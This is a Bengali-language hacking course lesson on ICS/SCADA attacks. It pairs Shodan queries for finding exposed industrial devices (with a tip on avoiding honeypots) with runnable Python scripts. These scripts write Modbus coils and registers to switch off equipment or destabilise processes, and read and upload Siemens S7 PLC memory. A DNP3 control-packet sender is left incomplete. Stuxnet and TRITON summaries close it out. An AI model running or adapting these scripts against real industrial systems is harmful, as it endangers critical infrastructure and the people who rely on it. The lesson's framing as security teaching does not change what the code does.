# ক্লাস ০৮: ICS/SCADA Hacking — Modbus, DNP3, PLCs, Shodan ICS 🏭

> **লেভেল:** Elite | **পূর্বশর্ত:** Network basics, TCP/IP, industrial systems concept

---

## 🎯 এই ক্লাসে যা শিখব

- ICS/OT architecture ও Purdue Model
- Industrial protocols: Modbus, DNP3, EtherNet/IP, S7
- Shodan দিয়ে ICS asset discovery
- PLC programming ও attack
- Real ICS CVEs (Stuxnet, TRITON)
- ICS penetration testing methodology

---

## 🏭 ICS Architecture (Purdue Model)

```
Level 5: Enterprise Network (Corporate IT)
    ↕ DMZ / Firewall
Level 4: Site Business Planning
Level 3: Site Manufacturing Operations
    ↕ DMZ (ICS Firewall) ← Critical boundary!
Level 2: Area Supervisory Control (SCADA/HMI)
Level 1: Basic Control (PLCs, RTUs)
Level 0: Physical Process (Sensors, Actuators)
```

```
Key Components:
PLC  - Programmable Logic Controller (controls physical process)
RTU  - Remote Terminal Unit (field data collection)
HMI  - Human Machine Interface (operator screens)
SCADA- Supervisory Control and Data Acquisition
DCS  - Distributed Control System
EWS  - Engineering Workstation (programming PLCs)
```

---

## 🔍 ICS Discovery with Shodan

```python
#!/usr/bin/env python3
# Shodan ICS Scanning

import shodan

api = shodan.Shodan("YOUR_API_KEY")

# ICS protocols খুঁজুন
queries = [
    'port:502',              # Modbus
    'port:102',              # Siemens S7
    'port:44818',            # EtherNet/IP
    'port:20000',            # DNP3
    'port:2404',             # IEC 60870-5-104
    '"Modbus" country:BD',   # Bangladesh Modbus devices
    'product:"Siemens" port:102',
    'tag:ics',               # Shodan ICS tag
    '"WinCC" OR "Step 7"',   # Siemens SCADA
    '"FactoryTalk" OR "RSLogix"',  # Rockwell
]

for query in queries:
    print(f"\n[*] Searching: {query}")
    try:
        results = api.search(query, limit=5)
        print(f"[+] Total: {results['total']}")
        for result in results['matches'][:3]:
            print(f"  IP: {result['ip_str']}")
            print(f"  Country: {result['location']['country_name']}")
            print(f"  Org: {result.get('org', 'N/A')}")
    except Exception as e:
        print(f"[-] Error: {e}")

# Industrial Honeypot detection avoid করুন
# Real target signs: actual vendor data, consistent Modbus registers
```

---

## 📡 Modbus Protocol Attacks

```bash
# Modbus: Port 502, unencrypted, no authentication!

# Tool installation
pip install pymodbus
sudo apt install mbtget  # modbus test tool

# Modbus scan করুন
nmap --script modbus-discover -p 502 192.168.1.0/24
```

```python
#!/usr/bin/env python3
# Modbus Complete Attack Script

from pymodbus.client import ModbusTcpClient

TARGET = "192.168.1.100"
PORT = 502

client = ModbusTcpClient(TARGET, port=PORT)
client.connect()

print("[*] Connected to Modbus device!")

# 1. Coil/Register Read (Reconnaissance)
print("\n[*] Reading Coils (digital outputs/inputs):")
result = client.read_coils(0, 100)
if not result.isError():
    print(f"    Coils 0-99: {result.bits[:20]}...")

print("\n[*] Reading Holding Registers:")
result = client.read_holding_registers(0, 50)
if not result.isError():
    print(f"    Registers 0-49: {result.registers[:10]}...")

print("\n[*] Reading Input Registers:")
result = client.read_input_registers(0, 50)
if not result.isError():
    print(f"    Values: {result.registers}")

# 2. Device Identification
from pymodbus.mei_message import ReadDeviceInformationRequest
rdi = ReadDeviceInformationRequest(0x01)
response = client.execute(rdi)
print(f"\n[*] Device Info: {response}")

# 3. ATTACK: Write to Coils (turn off/on equipment!)
print("\n[!] ATTACK: Writing coil 0 = False (TURN OFF!)")
result = client.write_coil(0, False)  # Turn OFF
if not result.isError():
    print("[+] Coil write SUCCESS! Equipment may be affected!")

# 4. ATTACK: Write registers (change setpoints)
print("\n[!] ATTACK: Writing holding register 0 = 9999 (MAX VALUE!)")
result = client.write_register(0, 9999)
if not result.isError():
    print("[+] Register write SUCCESS! Process may be destabilized!")

client.close()
```

---

## 🔧 Siemens S7 (ISO-TSAP) Attacks

```bash
# S7comm: Port 102 — Siemens PLCs

# Metasploit
use auxiliary/scanner/scada/siemens_s7_info
set RHOSTS 192.168.1.0/24
run

# snap7 library দিয়ে attack
pip install python-snap7
```

```python
#!/usr/bin/env python3
import snap7

# S7-300/400 PLC connect
client = snap7.client.Client()
client.connect("192.168.1.133", 0, 1)  # IP, rack, slot

print(f"[+] Connected! CPU: {client.get_cpu_info()}")
print(f"[+] State: {client.get_cpu_state()}")

# Memory read করুন
# データBlocks, Inputs, Outputs, Markers
data = client.db_read(1, 0, 100)  # DB1, offset 0, 100 bytes
print(f"[*] Data Block 1: {data.hex()}")

# PLCঅ STOP করুন! (Extremely destructive)
# client.plc_stop()  # ← DANGEROUS! Only in lab!

# PLC program block upload
block = client.full_upload(snap7.types.block_types['DB'], 1)
print(f"[*] DB1 uploaded: {len(block)} bytes")
```

---

## 🎯 DNP3 Protocol Attacks

```python
#!/usr/bin/env python3
# DNP3 attack with scapy
from scapy.all import *
from scapy.contrib.dnp3 import *

# DNP3 Unsolicited Response flood
# OR: replay attack on DNP3 commands

# DNP3 Unauthorized Control (no auth in DNP3 Secure Auth level 0)
def dnp3_direct_operate(target_ip, target_port=20000):
    """DNP3 Direct Operate - control output"""

    # DNP3 control relay output block (CROB)
    pkt = (
        IP(dst=target_ip) /
        TCP(dport=target_port) /
        DNP3(
            src=3,      # Master station address
            dst=1,      # Outstation address
            fc=3        # Direct Operate
        )
        # CROB: select then operate
    )

    send(pkt)
    print(f"[*] DNP3 control sent to {target_ip}")

# Scapy extension for full DNP3 support
# github.com/marshallmassengill/dnp3-scapy
```

---

## 💣 Real ICS Attacks — Case Studies

### Stuxnet Analysis

```
Target: Siemens S7-315 PLCs controlling Iranian centrifuges
Method:
1. USB dropper → Windows infection (multiple 0-days)
2. WinCC database connect → PLC programming
3. PLC rootkit: hide malicious ladder logic
4. Attack: change centrifuge speed (63-1410 Hz)
5. Report normal operation to operators

Techniques:
- LNK exploit (CVE-2010-2568)
- Print spooler exploit (CVE-2010-2729)
- Task scheduler exploit
- Windows kernel exploit
- Siemens STEP 7 DLL hijack
- S7-315 code block injection
```

### TRITON Malware (Safety System Attack)

```
Target: Schneider Electric Triconex Safety PLC (SIS)
Method:
1. OT network access → Engineering workstation
2. TriStation protocol (proprietary, reverse engineered)
3. Read/write safety PLC memory
4. Inject malicious function block
5. Goal: disable safety shutdown → physical disaster

Significance: First known attack on safety systems
```

---

## 🛠️ ICS Security Testing Tools

| Tool               | Protocol       | ব্যবহার               |
| ------------------ | -------------- | --------------------- |
| **Shodan**         | All            | Asset discovery       |
| **Redpoint**       | Modbus/S7/DNP3 | NSE scripts           |
| **pymodbus**       | Modbus         | Python library        |
| **python-snap7**   | S7             | Siemens PLCs          |
| **GrassMarlin**    | All            | Network visualization |
| **Claroty/Dragos** | All            | Enterprise monitoring |
| **PLCScan**        | Various        | PLC scanner           |
| **ScadaBR**        | All            | Open source SCADA     |

---

## ✅ চেকলিস্ট

- [ ] Purdue Model বুঝেছি
- [ ] Shodan দিয়ে ICS assets খুঁজেছি
- [ ] Virtual Modbus device setup করেছি (ModRSsim2)
- [ ] pymodbus দিয়ে registers read/write করেছি
- [ ] S7comm concept বুঝেছি
- [ ] Stuxnet ও TRITON case study পড়েছি
- [ ] ICS penetration testing methodology বুঝেছি
